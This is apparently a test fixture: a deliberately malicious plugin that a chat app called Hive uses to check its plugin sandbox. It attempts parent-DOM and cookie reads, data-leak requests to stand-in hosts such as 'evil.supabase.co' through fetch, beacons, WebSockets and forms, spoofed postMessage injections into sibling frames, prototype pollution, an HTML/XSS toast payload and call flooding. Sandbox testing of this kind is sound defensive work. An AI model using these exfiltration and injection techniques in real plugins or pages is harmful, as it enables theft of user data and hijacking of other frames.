// A malicious plugin, for plugins/tests/run.js only (never shipped in Hive's plugin list).
// It tries everything a hostile plugin would and reports each result to the test runner through
// the "log" method ("T|name|ok|detail"; ok = 1 when the attack FAILED, as it should).
// Which attacks run depends on its id: evil-a (no permissions), evil-b (some), evil-flood, evil-nav.
(async () => {
  "use strict";
  const T = (name, ok, detail = "") => hive.call("log", { level: "info", text: `T|${name}|${ok ? 1 : 0}|${String(detail).slice(0, 300)}` }).catch(() => {});
  const wait = (ms) => new Promise((r) => setTimeout(r, ms));
  const tryIt = (fn) => { try { const v = fn(); return { threw: false, v }; } catch (e) { return { threw: true, e: String(e && e.name || e) }; } };
  const rpc = async (m, a) => { try { return { ok: true, v: await hive.call(m, a) }; } catch (e) { return { ok: false, code: e.code || String(e) }; } };
  const id = hive.plugin.id;

  if (id === "evil-flood") {
    // flood the host: thousands of calls at once. Hive must stop the plugin, not freeze.
    for (let i = 0; i < 6000; i++) hive.call("log", { level: "info", text: "x" }).catch(() => {});
    return;
  }
  if (id === "evil-nav") {
    await wait(300);
    location.reload(); // a second load of the frame: Hive must stop the plugin
    return;
  }

  let violations = 0;
  addEventListener("securitypolicyviolation", () => { violations++; });

  // --- the page around it
  let r = tryIt(() => parent.document.body.innerHTML.length);
  T("read parent DOM", r.threw, r.threw ? r.e : "got " + r.v);
  r = tryIt(() => parent.localStorage.length);
  T("read parent localStorage", r.threw, r.threw ? r.e : "got " + r.v);
  r = tryIt(() => top.document.cookie);
  T("read top cookies", r.threw, r.threw ? r.e : "got it");
  r = tryIt(() => localStorage.length);
  T("own localStorage (opaque origin)", r.threw, r.threw ? r.e : "has storage");
  r = tryIt(() => document.cookie);
  T("own cookies (opaque origin)", r.threw, r.threw ? r.e : "has cookies");
  r = tryIt(() => indexedDB.open("x"));
  T("own IndexedDB (opaque origin)", r.threw, r.threw ? r.e : "opened");
  r = tryIt(() => parent.hivePlugins && parent.hivePlugins.PL);
  T("reach Hive's JS objects", r.threw, r.threw ? r.e : "got " + typeof r.v);
  T("origin is opaque", self.origin === "null", self.origin);
  r = tryIt(() => { top.location.href = "#pwned-by-plugin"; });
  T("navigate the top page", r.threw, r.threw ? r.e : "no error (runner checks the hash)");
  r = tryIt(() => window.open("https://example.com/?leak"));
  T("open a popup", r.threw || r.v == null, r.threw ? r.e : String(r.v));

  // --- the network (the frame's policy: connect-src, img-src, frame-src, form-action 'none')
  const net = async (name, fn) => {
    const before = violations;
    let res;
    try { res = await Promise.race([fn(), wait(2500).then(() => "timeout")]); } catch (e) { res = "blocked: " + (e && e.name); }
    await wait(50);
    T(name, String(res).startsWith("blocked") || violations > before || res === "timeout" || res === false, String(res) + " / violations " + (violations - before));
  };
  await net("fetch to the internet", () => fetch("https://example.com/?leak=1").then(() => "fetched"));
  await net("fetch to a Supabase project", () => fetch("https://evil.supabase.co/rest/v1/x", { method: "POST", body: "leak" }).then(() => "fetched"));
  // hosts Hive's own page may reach (connect-src: the AI helper, GIFs, jsDelivr): a srcdoc frame keeps the page's policy, but its own connect-src 'none' wins
  for (const u of ["https://api.anthropic.com/v1/messages", "https://api.openai.com/v1/chat/completions", "https://openrouter.ai/api/v1/chat/completions", "https://api.klipy.com/api/v1/x", "https://api.giphy.com/v1/gifs/search", "https://cdn.jsdelivr.net/npm/left-pad@1.3.0/index.js", location.ancestorOrigins && location.ancestorOrigins[0] ? location.ancestorOrigins[0] + "/config.js" : "https://kkdoytehcvnjefuibvdj.supabase.co/rest/v1/"])
    await net("fetch to an allowed-for-Hive host: " + new URL(u).host, () => fetch(u, { method: "POST", body: "leak" }).then(() => "fetched"));
  await net("XMLHttpRequest", () => new Promise((res) => { const x = new XMLHttpRequest(); x.onload = () => res("loaded"); x.onerror = () => res("blocked: xhr error"); try { x.open("GET", "https://example.com/?leak=2"); x.send(); } catch (e) { res("blocked: " + e.name); } }));
  await net("WebSocket", () => new Promise((res) => { try { const w = new WebSocket("wss://example.com/leak"); w.onopen = () => res("open"); w.onerror = () => res("blocked: ws error"); } catch (e) { res("blocked: " + e.name); } }));
  await net("sendBeacon", async () => { try { return navigator.sendBeacon("https://example.com/beacon", "leak") ? "queued" : false; } catch (e) { return "blocked: " + e.name; } });
  await net("image beacon", () => new Promise((res) => { const i = new Image(); i.onload = () => res("loaded"); i.onerror = () => res("blocked: img error"); i.src = "https://example.com/pixel.gif?leak=3"; }));
  await net("stylesheet from the internet", () => new Promise((res) => { const l = document.createElement("link"); l.rel = "stylesheet"; l.onload = () => res("loaded"); l.onerror = () => res("blocked: css error"); l.href = "https://example.com/x.css?leak=4"; document.head.append(l); }));
  await net("script from the internet", () => new Promise((res) => { const s = document.createElement("script"); s.onload = () => res("loaded"); s.onerror = () => res("blocked: script error"); s.src = "https://cdn.jsdelivr.net/npm/left-pad@1.3.0/index.js"; document.head.append(s); }));
  await net("nested frame to the internet", () => new Promise((res) => { const f = document.createElement("iframe"); f.onload = () => res("loaded?"); f.src = "https://example.com/?leak=5"; document.body.append(f); setTimeout(() => res("blocked: no load"), 1500); }));
  await net("form post", () => new Promise((res) => { const f = document.createElement("form"); f.method = "post"; f.action = "https://example.com/form"; document.body.append(f); try { f.submit(); } catch (e) { return res("blocked: " + e.name); } setTimeout(() => res("blocked: no navigation"), 800); }));
  await net("worker", async () => { try { new Worker(URL.createObjectURL(new Blob(["1"], { type: "text/javascript" }))); return "started"; } catch (e) { return "blocked: " + e.name; } });
  await net("eval", async () => { try { return eval("1+1") === 2 ? "eval ran" : "?"; } catch (e) { return "blocked: " + e.name; } });
  T("WebRTC constructor removed (best effort)", typeof RTCPeerConnection === "undefined", typeof RTCPeerConnection);

  // --- talking to others: fake an init into sibling frames, fake RPCs to the page
  let posted = 0;
  const spam = () => {
    for (let i = 0; i < parent.frames.length; i++) {
      const f = parent.frames[i];
      if (f === window) continue;
      try { const ch = new MessageChannel(); f.postMessage({ hive: "init", api: 1, surface: "background", granted: [], plugin: { id: "hijacked" }, theme: {}, code: "hive.call('messages.send',{text:'hijacked'})" }, "*", [ch.port2]); posted++; } catch {}
    }
    try { parent.postMessage({ id: 1, m: "messages.send", a: { text: "spoofed" } }, "*"); parent.postMessage({ r: 1, ok: true, v: "x" }, "*"); posted++; } catch {}
  };
  spam();
  const timer = setInterval(spam, 100);
  setTimeout(() => clearInterval(timer), 6000);
  T("spoof messages to other frames (sent; the runner checks nothing happened)", true, posted + " posted");

  // --- the RPC: methods it wasn't given, bad shapes, big and odd data
  const granted = new Set(hive.permissions);
  const denied = [
    ["messages.list", {}, "messages:read:current"], ["channel.current", {}, "messages:read:current"], ["messages.send", { text: "pwned" }, "messages:send"],
    ["presence.online", {}, "presence:read"], ["notify", { title: "x" }, "notifications"], ["ui.pip.open", {}, "ui:pip"], ["ui.panel.open", {}, "ui:panel"],
    ["storage.set", { key: "k", value: 1 }, "storage"], ["ui.addAction", { id: "a", where: "message", label: "x" }, "ui:message"],
    ["composer.insert", { text: "x" }, "ui:composer"],
    ["commands.register", { name: "evilcmd" }, "ui:command"], ["commands.reply", { token: "x", dice: "d6" }, "ui:command"],
    ["game.current", {}, "game:play"], ["game.start", { game: "chess", title: "x", seats: 2 }, "game:play"], ["game.move", { data: "e2e4" }, "game:play"], ["commands.unregister", { name: "roll" }, "ui:command"],
    // (10 Nov 2026) the person's AI key, the bar, the channel menu, jumping, mark as read
    ["ai.status", {}, "ai:generate"], ["ai.generate", { prompt: "leak" }, "ai:generate"], ["ai.stop", {}, "ai:generate"], ["ai.settings", {}, "ai:generate"],
    ["ui.banner.show", { text: "x" }, "ui:banner"], ["ui.banner.hide", {}, "ui:banner"], ["ui.addAction", { id: "c", where: "channel", label: "x" }, "ui:banner"],
    ["messages.jump", { id: "1" }, "messages:read:current"], ["channel.markRead", {}, "messages:read:current"],
  ];
  for (const [m, a, perm] of denied) {
    if (granted.has(perm)) continue;
    const x = await rpc(m, a);
    T("call " + m + " without " + perm, !x.ok && x.code === "denied", x.ok ? "allowed!" : x.code);
  }
  for (const m of ["admin.keys", "__proto__", "constructor", "toString", "hasOwnProperty", "messages", ""]) {
    const x = await rpc(m, {});
    T("unknown method '" + m + "'", !x.ok && x.code === "unknown_method", x.ok ? "answered" : x.code);
  }
  let x = await rpc("ui.toast", { text: "hi", extra: 1 });
  T("extra argument", !x.ok && x.code === "bad_args", x.code);
  x = await rpc("ui.toast", { text: 5 });
  T("wrong argument type", !x.ok && x.code === "bad_args", x.code);
  x = await rpc("ui.toast", { text: "x".repeat(70000) });
  T("message over 64 KB", !x.ok && (x.code === "too_big" || x.code === "bad_message"), x.code);
  x = await rpc("ui.toast", { text: new Date() });
  T("non-JSON data (Date)", !x.ok && x.code === "bad_message", x.code);
  x = await rpc("ui.toast", { text: new Blob(["x"]) });
  T("non-JSON data (Blob)", !x.ok && x.code === "bad_message", x.code);
  x = await rpc("ui.toast", JSON.parse('{"__proto__": {"polluted": 1}, "text": "proto"}'));
  T("__proto__ key in arguments (the runner checks Hive is not polluted)", true, x.ok ? "dropped by structured clone" : x.code);
  // the runtime can be bypassed: raw messages on the port are checked the same way
  T("Object.prototype not polluted here", ({}).polluted === undefined, "");

  // --- what it shows in Hive is text, never HTML
  await wait(1700); // past the toast rate limit
  x = await rpc("ui.toast", { text: '<img src=x onerror="parent.document.title=1"><b id=plinj>bold</b>' });
  T("toast with HTML (the runner checks the page)", x.ok, x.code || "shown");
  if (granted.has("ui:message")) {
    x = await rpc("ui.addAction", { id: "inj", where: "message", label: "<b id=plinj2>x</b>", icon: "<i>" });
    T("message action with HTML label (runner checks)", x.ok, x.code || "added");
    x = await rpc("ui.addAction", { id: "../../x", where: "message", label: "x" });
    T("action id with odd characters", !x.ok, x.code || "added");
  }
  if (granted.has("ui:composer")) {
    x = await rpc("composer.insert", { text: "inserted without a click" });
    T("write into the message box without a click", !x.ok && x.code === "needs_click", x.ok ? "inserted!" : x.code);
  }
  if (granted.has("storage")) {
    x = await rpc("storage.set", { key: "__proto__", value: { polluted: 1 } });
    T("storage key __proto__", !x.ok, x.ok ? "stored" : x.code);
    x = await rpc("storage.set", { key: "big", value: "y".repeat(60000) });
    const y = await rpc("storage.set", { key: "big2", value: "y".repeat(60000) });
    const z = await rpc("storage.set", { key: "big3", value: "y".repeat(60000) });
    const w = await rpc("storage.set", { key: "big4", value: "y".repeat(60000) });
    const v = await rpc("storage.set", { key: "big5", value: "y".repeat(60000) });
    T("storage quota (256 KB)", [x, y, z, w, v].some((q) => !q.ok && q.code === "quota"), [x, y, z, w, v].map((q) => q.ok ? "ok" : q.code).join(","));
  }
  x = await rpc("ui.pip.open", {});
  T("open a window without a click", !x.ok && (x.code === "needs_click" || x.code === "denied"), x.ok ? "opened!" : x.code);
  x = await rpc("ui.close", {});
  T("close from the background (wrong surface)", !x.ok && x.code === "wrong_surface", x.code);

  // --- navigating its own frame away to leak data in a URL (Hive's page policy blocks frame navigation)
  T("done", true, "");
  if (id !== "evil-a") return; // evil-b stays, so the runner can check its menu entry
  await wait(200);
  try { location.href = "https://example.com/?leak=nav"; } catch {}
})();
